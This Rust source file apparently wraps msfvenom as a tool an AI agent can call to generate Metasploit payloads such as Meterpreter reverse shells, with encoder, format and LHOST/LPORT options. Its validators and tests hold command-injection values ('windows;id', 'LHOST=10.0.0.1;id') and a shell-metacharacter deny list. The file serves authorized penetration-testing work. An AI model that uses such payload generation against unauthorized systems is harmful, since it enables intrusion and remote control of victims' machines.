use async_trait::async_trait;
use kali_mcp_core::{CommandSpec, ExternalCommandTool, Tool, ToolContext, ToolError, ToolOutput};
use serde_json::{json, Value};

/// Output formats accepted by this adapter. A conservative subset of
/// `msfvenom --list formats`; values are passed as a single `-f` argument.
const FORMATS: [&str; 30] = [
    "raw",
    "exe",
    "exe-small",
    "elf",
    "elf-so",
    "macho",
    "dll",
    "msi",
    "asp",
    "aspx",
    "jsp",
    "war",
    "jar",
    "py",
    "rb",
    "pl",
    "php",
    "sh",
    "c",
    "csharp",
    "java",
    "js_le",
    "powershell",
    "psh",
    "ps1",
    "vba",
    "vba-exe",
    "vba-psh",
    "vbs",
    "hta-psh",
];

pub struct MsfvenomTool;

#[async_trait]
impl Tool for MsfvenomTool {
    fn name(&self) -> &'static str {
        "msfvenom_generate"
    }
    fn description(&self) -> &'static str {
        "Generate a Metasploit payload with msfvenom against an explicitly authorized target (stdout output, no files written)."
    }
    fn input_schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "payload": {"type": "string", "description": "Metasploit payload, e.g. windows/meterpreter/reverse_tcp"},
                "format": {"type": "string", "enum": FORMATS, "description": "Output format (default raw)"},
                "arch": {"type": "string", "description": "Architecture for --payload and --encoders, e.g. x86 or x64"},
                "platform": {"type": "string", "description": "Platform for --payload, e.g. windows"},
                "encoder": {"type": "string", "description": "Encoder to use, e.g. x86/shikata_ga_nai"},
                "bad_chars": {"type": "string", "description": "Characters to avoid, e.g. \\x00\\xff"},
                "nopsled": {"type": "integer", "minimum": 0, "maximum": 1024, "description": "Prepended nopsled length, default 0"},
                "space": {"type": "integer", "minimum": 1, "maximum": 8192, "description": "Maximum size of the resulting payload"},
                "iterations": {"type": "integer", "minimum": 1, "maximum": 10, "description": "Encoder iterations, default 1"},
                "options": {"type": "object", "additionalProperties": {"type": "string"}, "maxProperties": 32, "description": "Payload options as KEY=value pairs, e.g. {\"LHOST\":\"10.0.0.1\",\"LPORT\":\"4444\"}"}
            },
            "required": ["payload"],
            "additionalProperties": false
        })
    }
    async fn execute(&self, args: Value, ctx: &ToolContext) -> Result<ToolOutput, ToolError> {
        self.run_external(args, ctx).await
    }
}

#[async_trait]
impl ExternalCommandTool for MsfvenomTool {
    fn build_command(&self, args: &Value) -> Result<CommandSpec, ToolError> {
        let payload = args
            .get("payload")
            .and_then(Value::as_str)
            .ok_or_else(|| ToolError::Validation("payload is required".into()))?;
        if !valid_module_name(payload) {
            return Err(ToolError::Validation(
                "payload must look like windows/meterpreter/reverse_tcp (lowercase alphanumerics, '/', '_')".into(),
            ));
        }
        let mut argv = vec!["-p".to_string(), payload.into()];
        if let Some(arch) = args.get("arch").and_then(Value::as_str) {
            if !valid_token(arch, 32) {
                return Err(ToolError::Validation(
                    "arch must be 1-32 chars of letters, digits, '_', '+', or '-'".into(),
                ));
            }
            argv.extend(["-a".into(), arch.into()]);
        }
        if let Some(platform) = args.get("platform").and_then(Value::as_str) {
            if !valid_token(platform, 64) {
                return Err(ToolError::Validation(
                    "platform must be 1-64 chars of letters, digits, '_', '+', '-', or ','".into(),
                ));
            }
            argv.extend(["--platform".into(), platform.into()]);
        }
        if let Some(encoder) = args.get("encoder").and_then(Value::as_str) {
            if !valid_module_name(encoder) {
                return Err(ToolError::Validation(
                    "encoder must look like x86/shikata_ga_nai (lowercase alphanumerics, '/', '_')"
                        .into(),
                ));
            }
            argv.extend(["-e".into(), encoder.into()]);
        }
        if let Some(bad) = args.get("bad_chars").and_then(Value::as_str) {
            if !valid_bad_chars(bad) {
                return Err(ToolError::Validation(
                    r#"bad_chars must be hex escapes like \x00\xff"#.into(),
                ));
            }
            argv.extend(["-b".into(), bad.into()]);
        }
        let nopsled = bounded_int(args, "nopsled", 0, 1024, 0)?;
        if nopsled > 0 {
            argv.extend(["-n".into(), nopsled.to_string()]);
        }
        if let Some(space) = args.get("space") {
            let n = space
                .as_u64()
                .filter(|n| (1..=8192).contains(n))
                .ok_or_else(|| {
                    ToolError::Validation("space must be an integer between 1 and 8192".into())
                })?;
            argv.extend(["-s".into(), n.to_string()]);
        }
        let iterations = bounded_int(args, "iterations", 1, 10, 1)?;
        if iterations > 1 {
            argv.extend(["-i".into(), iterations.to_string()]);
        }
        if let Some(format) = args.get("format").and_then(Value::as_str) {
            if !FORMATS.contains(&format) {
                return Err(ToolError::Validation(format!(
                    "format must be one of: {}",
                    FORMATS.join(",")
                )));
            }
            argv.extend(["-f".into(), format.into()]);
        }
        if let Some(options) = args.get("options") {
            for pair in parse_options(options)? {
                argv.push(pair);
            }
        }
        // No -o/--out, -x/--template, or -c/--add-code: output goes to
        // stdout and no local files are read or written.
        Ok(CommandSpec {
            program: "msfvenom".into(),
            args: argv,
            env: vec![],
        })
    }
}

/// Payload and encoder names: `windows/meterpreter/reverse_tcp`.
fn valid_module_name(s: &str) -> bool {
    if s.is_empty() || s.len() > 128 || s.starts_with('-') || s.starts_with('/') {
        return false;
    }
    if !s.contains('/') || s.contains("//") || s.ends_with('/') {
        return false;
    }
    s.bytes()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'/' || b == b'_')
}

/// Arch / platform tokens passed as a single argv element (no shell).
fn valid_token(s: &str, max: usize) -> bool {
    if s.is_empty() || s.len() > max || s.starts_with('-') {
        return false;
    }
    s.bytes()
        .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'+' || b == b'-' || b == b',')
}

fn valid_bad_chars(s: &str) -> bool {
    if s.is_empty() || s.len() > 256 || !s.len().is_multiple_of(4) {
        return false;
    }
    let bytes = s.as_bytes();
    bytes.chunks(4).all(|c| {
        c[0] == b'\\' && c[1] == b'x' && c[2].is_ascii_hexdigit() && c[3].is_ascii_hexdigit()
    })
}

fn bounded_int(
    args: &Value,
    key: &str,
    min: u64,
    max: u64,
    default: u64,
) -> Result<u64, ToolError> {
    match args.get(key) {
        None => Ok(default),
        Some(value) => value
            .as_u64()
            .filter(|n| (min..=max).contains(n))
            .ok_or_else(|| {
                ToolError::Validation(format!("{key} must be an integer between {min} and {max}"))
            }),
    }
}

/// Payload options as `KEY=value` elements, each a single argv entry.
fn parse_options(options: &Value) -> Result<Vec<String>, ToolError> {
    let map = options
        .as_object()
        .ok_or_else(|| ToolError::Validation("options must be an object".into()))?;
    if map.len() > 32 {
        return Err(ToolError::Validation(
            "options must contain at most 32 entries".into(),
        ));
    }
    let mut pairs = Vec::with_capacity(map.len());
    for (key, value) in map {
        if !valid_option_key(key) {
            return Err(ToolError::Validation(
                "options keys must start with a letter and contain 1-32 letters, digits, or '_'"
                    .into(),
            ));
        }
        let val = value
            .as_str()
            .ok_or_else(|| ToolError::Validation("options values must be strings".into()))?;
        if !valid_option_value(val) {
            return Err(ToolError::Validation(
                "options values must be 1-1024 chars without whitespace or shell syntax".into(),
            ));
        }
        pairs.push(format!("{key}={val}"));
    }
    pairs.sort();
    Ok(pairs)
}

fn valid_option_key(s: &str) -> bool {
    if s.is_empty() || s.len() > 32 {
        return false;
    }
    let mut chars = s.bytes();
    match chars.next() {
        Some(b) if b.is_ascii_alphabetic() => {}
        _ => return false,
    }
    chars.all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

fn valid_option_value(s: &str) -> bool {
    if s.is_empty() || s.len() > 1024 || s.starts_with('-') {
        return false;
    }
    !s.chars().any(|c| {
        c.is_whitespace()
            || c.is_control()
            || matches!(
                c,
                ';' | '|'
                    | '&'
                    | '`'
                    | '$'
                    | '('
                    | ')'
                    | '<'
                    | '>'
                    | '"'
                    | '\''
                    | '\\'
                    | '*'
                    | '?'
                    | '~'
                    | '#'
            )
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn builds_minimal_payload_command() {
        let tool = MsfvenomTool;
        let spec = tool
            .build_command(&json!({"payload": "windows/meterpreter/reverse_tcp"}))
            .unwrap();
        assert_eq!(spec.program, "msfvenom");
        assert_eq!(spec.args, ["-p", "windows/meterpreter/reverse_tcp"]);
    }
    #[test]
    fn builds_full_payload_command() {
        let tool = MsfvenomTool;
        let spec = tool
            .build_command(&json!({
                "payload": "windows/meterpreter/reverse_tcp",
                "format": "exe",
                "arch": "x86",
                "platform": "windows",
                "encoder": "x86/shikata_ga_nai",
                "bad_chars": "\\x00\\xff",
                "nopsled": 16,
                "space": 1024,
                "iterations": 2,
                "options": {"LHOST": "10.0.0.1", "LPORT": "4444"}
            }))
            .unwrap();
        assert_eq!(
            spec.args,
            [
                "-p",
                "windows/meterpreter/reverse_tcp",
                "-a",
                "x86",
                "--platform",
                "windows",
                "-e",
                "x86/shikata_ga_nai",
                "-b",
                "\\x00\\xff",
                "-n",
                "16",
                "-s",
                "1024",
                "-i",
                "2",
                "-f",
                "exe",
                "LHOST=10.0.0.1",
                "LPORT=4444"
            ]
        );
    }
    #[test]
    fn rejects_bad_payloads_formats_and_options() {
        let tool = MsfvenomTool;
        for payload in [
            "",
            "--help",
            "reverse_tcp",
            "WINDOWS/meterpreter/reverse_tcp",
            "windows;id",
            "windows/meterpreter/reverse_tcp ",
        ] {
            assert!(
                tool.build_command(&json!({"payload": payload})).is_err(),
                "payload should be rejected: {payload}"
            );
        }
        assert!(tool
            .build_command(&json!({"payload": "windows/meterpreter/reverse_tcp", "format": "docx"}))
            .is_err());
        assert!(tool
            .build_command(
                &json!({"payload": "windows/meterpreter/reverse_tcp", "bad_chars": "00ff"})
            )
            .is_err());
        assert!(
            tool
                .build_command(&json!({"payload": "windows/meterpreter/reverse_tcp", "options": {"LHOST": "10.0.0.1;id"}}))
                .is_err()
        );
        assert!(
            tool
                .build_command(&json!({"payload": "windows/meterpreter/reverse_tcp", "options": {"-LHOST": "10.0.0.1"}}))
                .is_err()
        );
        assert!(tool
            .build_command(&json!({"payload": "windows/meterpreter/reverse_tcp", "nopsled": 1025}))
            .is_err());
    }
    #[test]
    fn schema_requires_payload() {
        let schema = MsfvenomTool.input_schema();
        assert_eq!(schema["required"], json!(["payload"]));
        assert_eq!(schema["additionalProperties"], json!(false));
    }
}
